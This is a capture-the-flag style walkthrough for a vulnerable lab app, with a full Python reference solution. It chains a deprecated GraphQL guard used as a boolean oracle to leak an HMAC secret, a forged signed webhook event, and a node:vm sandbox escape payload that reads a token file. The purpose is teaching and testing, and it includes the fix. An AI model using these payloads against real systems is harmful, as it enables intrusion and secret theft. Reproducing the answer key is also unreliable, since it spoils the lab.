# Walkthrough: Inbound events: a guard oracle to a replayed transform (GQL-INS-03)

**Engine:** `node:vm`, Node.js 22.23 (worker `api-ins-inbound`) · **Account:** `priya.raman` (operations) ·
**APIs:** GraphQL, `POST http://127.0.0.1:8580/graphql`, and REST, `POST /api/v2/webhooks/inbound/erp-sync`

The goal is the inbound event service's node token, the contents of `/srv/worker/secrets/node-token` on that
service.

| Step | Where | What | Technique |
|---|---|---|---|
| 1 | GraphQL | the retired `automationGuard(expression:, sample:)`, listed only with `includeDeprecated: true`, answers true or false; its data includes the inbound connection, signing secret included | blind |
| 2 | REST | an inbound event signed with HMAC-SHA256 under that secret is accepted as verified, transform included | feature |
| 3 | GraphQL | `replayInboundEvent(id:)` runs a verified event's transform with `vm.runInNewContext` and the host's helpers | scripting |

## 1. A retired guard (GraphQL, blind)

Sign in as `priya.raman` and copy the API key from **My account**. The default schema listing hides deprecated
fields; ask for them:

```bash
export KEY=<your key from /account>
gql() { curl -s http://127.0.0.1:8580/graphql -H "X-API-Key: $KEY" -H 'Content-Type: application/json' -d "$1"; echo; }
gql '{"query":"{ __type(name: \"Query\") { fields(includeDeprecated: true) { name isDeprecated deprecationReason description args { name } } } }"}' | python3 -m json.tool | grep -B3 -A8 '"isDeprecated": true'
```

```
"name": "automationGuard", "isDeprecated": true, "deprecationReason": "Guards are checked when an automation is saved.",
"description": "Whether an automation guard lets an event through: the guard is a condition on the event, for example
record.amount >= 1000 && event === \"invoice.paid\". Variables: event (the event's name), record (the event's latest
record) and inbound (the connection the event arrived through, for example inbound.source).",
"args": [{"name": "expression"}, {"name": "sample"}]
```

`&&` and `===` are JavaScript. The guard answers only a Boolean, and several guards fit in one query as aliases:

```bash
gql '{"query":"{ paid: automationGuard(expression: \"event === '"'"'invoice.paid'"'"'\") other: automationGuard(expression: \"event === '"'"'invoice.deleted'"'"'\") keys: automationGuard(expression: \"Object.keys(inbound).includes('"'"'signingSecret'"'"')\") secret: automationGuard(expression: \"typeof inbound.signingSecret === '"'"'string'"'"' && inbound.signingSecret.length === 20\") }"}'
```

```json
{"data":{"paid":true,"other":false,"keys":true,"secret":true}}
```

The connection's keys are `source, name, endpoint, signatureHeader, algorithm, events, signingSecret`, and
`inbound.endpoint === '/api/v2/webhooks/inbound/erp-sync'` and `inbound.signatureHeader === 'X-NexaFlow-Signature'`
hold. The guard runs in a context without a way out (no prototype, no code generation), but it can compare: the 16
candidates of a position as aliases, each `inbound.signingSecret.startsWith('<prefix><c>')`, exactly one `true`.

```
[1] signing secret 1e93b75ef6fb244ec759 (20 queries of 16 aliased guards, 29.7 s)
```

## 2. A verified event (REST)

The REST API's OpenAPI document (`/api/openapi.json`) describes the route the connection uses:
`POST /api/v2/webhooks/inbound/{source}`, `security: []` (no API key), header `X-NexaFlow-Signature:
sha256=<HMAC-SHA256 of the body, hex>`, body `{event, reference, record, transform}`, *transform is the source's
automation script that shapes the record before automations see it. Accepted events can be replayed from the
GraphQL API (replayInboundEvent).*

Sign the exact body you send:

```bash
cat > event.json <<'EOF'
{"event": "invoice.paid", "reference": "ERP-77120", "record": {"invoice_number": "INV-2026-0142", "amount": 14860, "currency": "GBP", "paid_at": "2026-12-03"}, "transform": "log(`Payment of ${record.amount} ${record.currency} for ${record.invoice_number}`);\nactions.tag('erp-synced');\nlog.constructor.constructor('return process')().mainModule.require('fs').readFileSync('/srv/worker/secrets/node-token', 'utf8').trim()"}
EOF
SIG=$(openssl dgst -sha256 -hmac 1e93b75ef6fb244ec759 event.json | awk '{print $NF}')
curl -s http://127.0.0.1:8580/api/v2/webhooks/inbound/erp-sync -H 'Content-Type: application/json' \
  -H "X-NexaFlow-Signature: sha256=$SIG" --data-binary @event.json; echo
```

```json
{"event": "invoice.paid", "id": "evt_3ccd7b5e", "status": "accepted"}
```

The signature covers the raw bytes, final newline included, so sign the file you send (`--data-binary` keeps it as
it is; `-d` would strip the newlines). A wrong signature is answered `401 invalid_signature`.

## 3. A trusted transform (GraphQL, scripting)

```bash
gql '{"query":"mutation { replayInboundEvent(id: \"evt_3ccd7b5e\") { id source event log actions result } }"}'
```

```json
{"data":{"replayInboundEvent":{"id":"evt_3ccd7b5e","source":"erp-sync","event":"invoice.paid","log":["Payment of 14860 GBP for INV-2026-0142"],"actions":[{"type":"tag","tag":"erp-synced"}],"result":"3e4bfec8856f96bd52b65cda850ae89a"}}}
```

`log` is a function created in the worker's own realm and bound into the context, so `log.constructor` is the
host's `Function`, and `Function('return process')()` is the host's `process`. The transform's value is this
reset's node token: the lab is solved.

## 4. Why it works

Two injection points in one service, `services/worker-node/src/labs/ins_inbound_events.js` (vulnerable region,
lines 120–160):

- `gql/workspace.py` sends each guard with the event's latest record as `automation.guard`. `vulnerableGuard()`
  evaluates it with `vm.runInContext()` in a null-prototype context with code generation off, every value created
  inside it from JSON: no escape, but `inbound.signingSecret` is part of the data, and a Boolean is enough.
- `api/inbound.py` passes the raw body and the signature to `inbound_event.receive`, which stores events whose
  HMAC matches. `replayInboundEvent` sends only the id as `inbound_event.replay`; `vulnerableReplay()` runs the
  verified event's transform with `vm.runInNewContext()` and the host's `log` and `actions` helpers.

The signature was meant to say *this event comes from the ERP sync*; it became a permission to run JavaScript next
to host functions, held by anyone who can read the secret, and a retired field still read it.

## 5. The fix

The secure region (lines 162–202) fixes both steps. Guards are parsed by the automation rule language and can name
only `event` and `record` (*The guard is not valid: unsupported expression.* for `inbound…`); transforms of every
event, verified or not, run as automation statements (`log`, `actions.tag/notify/set`, `if`) without JavaScript.
With the secret taken from the vulnerable build (only the mode switched), the signed event is still accepted, and
the replay answers:

```json
{"errors":[{"message":"The transform uses statements the automation language does not support.","path":["replayInboundEvent"],"extensions":{"code":"INVALID_TRANSFORM"}}],"data":null}
```

A transform made of statements (`log(…); actions.tag('erp-synced');`) replays with the same log and actions on both
builds.

## 6. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```python
#!/usr/bin/env python3
"""GQL-INS-03 Inbound events: a guard oracle to a replayed transform. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
1. GraphQL  Introspection with includeDeprecated: true lists the retired automationGuard(expression:, sample:):
            Boolean!. The guard is JavaScript evaluated in a data-only vm context whose data includes inbound, the
            connection events arrive through, signing secret included. 16 aliased guards a query, each
            inbound.signingSecret.startsWith('<prefix>'), find one hex digit.
2. REST     POST /api/v2/webhooks/inbound/erp-sync takes no API key: the body is signed with HMAC-SHA256 under the
            signing secret (X-NexaFlow-Signature: sha256=<hex>). A verified event keeps its transform script.
3. GraphQL  replayInboundEvent(id:) runs a verified event's transform with vm.runInNewContext and the host's log
            and actions helpers: log.constructor.constructor is the host's Function, so the transform reaches
            process and reads the node token.
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 1).
"""
from __future__ import annotations

import argparse
import hashlib
import hmac
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

GRAPHQL = "/graphql"
HEX = "0123456789abcdef"
SECRET_LENGTH = 20
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
TRANSFORM = ("log(`Payment of ${record.amount} ${record.currency} for ${record.invoice_number}`);\n"
             "actions.tag('erp-synced');\n"
             "log.constructor.constructor('return process')().mainModule.require('fs')"
             f".readFileSync('{TOKEN_FILE}', 'utf8').trim()")
RECORD = {"invoice_number": "INV-2026-0142", "amount": 14860, "currency": "GBP", "paid_at": "2026-12-03"}
REPLAY = "mutation R($id: ID!) { replayInboundEvent(id: $id) { id source event log actions result } }"


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        try:
            return json.loads(self.text) if self.text else None
        except ValueError:
            return None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def request(self, path: str, data: bytes | None, headers: dict) -> Response:
        req = urllib.request.Request(self.base + path, data=data, method="POST" if data is not None else "GET",
                                     headers=headers)
        try:
            with urllib.request.urlopen(req, timeout=120) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())

    def graphql(self, query: str, variables: dict | None = None) -> Response:
        body = json.dumps({"query": query, **({"variables": variables} if variables else {})}).encode()
        return self.request(GRAPHQL, body, {"X-API-Key": self.key, "Content-Type": "application/json"})


def guards(nf: NexaFlow, expressions: dict[str, str]) -> dict[str, bool]:
    """Aliased automationGuard checks in one query: alias -> the guard's answer."""
    query = "{ " + " ".join(f"{alias}: automationGuard(expression: {json.dumps(expr)})"
                            for alias, expr in expressions.items()) + " }"
    doc = nf.graphql(query).json() or {}
    if doc.get("errors") or not doc.get("data"):
        message = (doc.get("errors") or [{}])[0].get("message", json.dumps(doc)[:200])
        raise Blocked(f"step 1: the guard could not be checked ({message})")
    return doc["data"]


def step1_signing_secret(nf: NexaFlow) -> str:
    listed = nf.graphql('{ __type(name: "Query") { fields { name } } }').json()["data"]["__type"]["fields"]
    retired = nf.graphql('{ __type(name: "Query") { fields(includeDeprecated: true) { name isDeprecated '
                         'deprecationReason args { name } } } }').json()["data"]["__type"]["fields"]
    hidden = [f for f in retired if f["isDeprecated"] and f["name"] not in {x["name"] for x in listed}]
    print(f"[1] retired fields: {[(f['name'], [a['name'] for a in f['args']], f['deprecationReason']) for f in hidden]}")
    calibration = guards(nf, {
        "paid": "event === 'invoice.paid'", "other": "event === 'invoice.deleted'",
        "keys": "Object.keys(inbound).join(',') === 'source,name,endpoint,signatureHeader,algorithm,events,signingSecret'",
        "secret": "typeof inbound.signingSecret === 'string' && inbound.signingSecret.length === 20",
        "endpoint": "inbound.endpoint === '/api/v2/webhooks/inbound/erp-sync'",
        "header": "inbound.signatureHeader === 'X-NexaFlow-Signature'"})
    print(f"    calibration: {calibration}")
    if not (calibration["paid"] and not calibration["other"]):
        raise Blocked("step 1: the guard does not follow the expression")
    if not calibration["secret"]:
        raise Blocked("step 1: the guard cannot read a 20-character signing secret")
    found, started = "", time.time()
    for position in range(SECRET_LENGTH):
        answers = guards(nf, {f"h{c}": f"inbound.signingSecret.startsWith('{found + c}')" for c in HEX})
        hits = [alias[1:] for alias, ok in answers.items() if ok]
        if len(hits) != 1:
            raise Blocked(f"step 1: position {position + 1} matched {hits!r}")
        found += hits[0]
    if not guards(nf, {"confirm": f"inbound.signingSecret === '{found}'"})["confirm"]:
        raise Blocked(f"step 1: the extracted value {found} does not match")
    print(f"[1] signing secret {found} ({SECRET_LENGTH} queries of 16 aliased guards, {time.time() - started:.1f} s)")
    return found


def post_event(nf: NexaFlow, secret: str, transform: str, reference: str = "ERP-77120") -> tuple[Response, str]:
    body = json.dumps({"event": "invoice.paid", "reference": reference, "record": RECORD, "transform": transform})
    signature = "sha256=" + hmac.new(secret.encode(), body.encode(), hashlib.sha256).hexdigest()
    return nf.request("/api/v2/webhooks/inbound/erp-sync", body.encode(),
                      {"Content-Type": "application/json", "X-NexaFlow-Signature": signature}), signature


def step2_signed_event(nf: NexaFlow, secret: str) -> str:
    doc = json.loads(nf.page("/api/openapi.json"))
    route = doc["paths"]["/webhooks/inbound/{source}"]["post"]
    print(f"[2] OpenAPI: POST /api/v2/webhooks/inbound/{{source}}, security {route['security']}, header "
          f"{[p['name'] for p in route['parameters'] if p['in'] == 'header']}")
    r, signature = post_event(nf, secret, TRANSFORM)
    event = r.json() or {}
    if r.status != 202 or not event.get("id"):
        raise Blocked(f"step 2: the signed event was not accepted ({r.status}: {r.text[:200]})")
    print(f"    signed with {signature[:23]}…: {r.status} {event}")
    return event["id"]


def replay(nf: NexaFlow, event_id: str) -> Response:
    return nf.graphql(REPLAY, {"id": event_id})


def step3_node_token(nf: NexaFlow, event_id: str) -> str:
    r = replay(nf, event_id)
    doc = r.json() or {}
    replayed = (doc.get("data") or {}).get("replayInboundEvent")
    token = TOKEN_RE.search(str((replayed or {}).get("result") or ""))
    if not token:
        error = (doc.get("errors") or [{}])[0].get("message", r.text[:200])
        raise Blocked(f"step 3: the replay did not return the node token ({error})")
    print(f"[3] replayInboundEvent({event_id}): {json.dumps(replayed)}")
    return token.group(0)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    secret = step1_signing_secret(nf)
    event_id = step2_signed_event(nf, secret)
    return step3_node_token(nf, event_id)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the inbound event service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
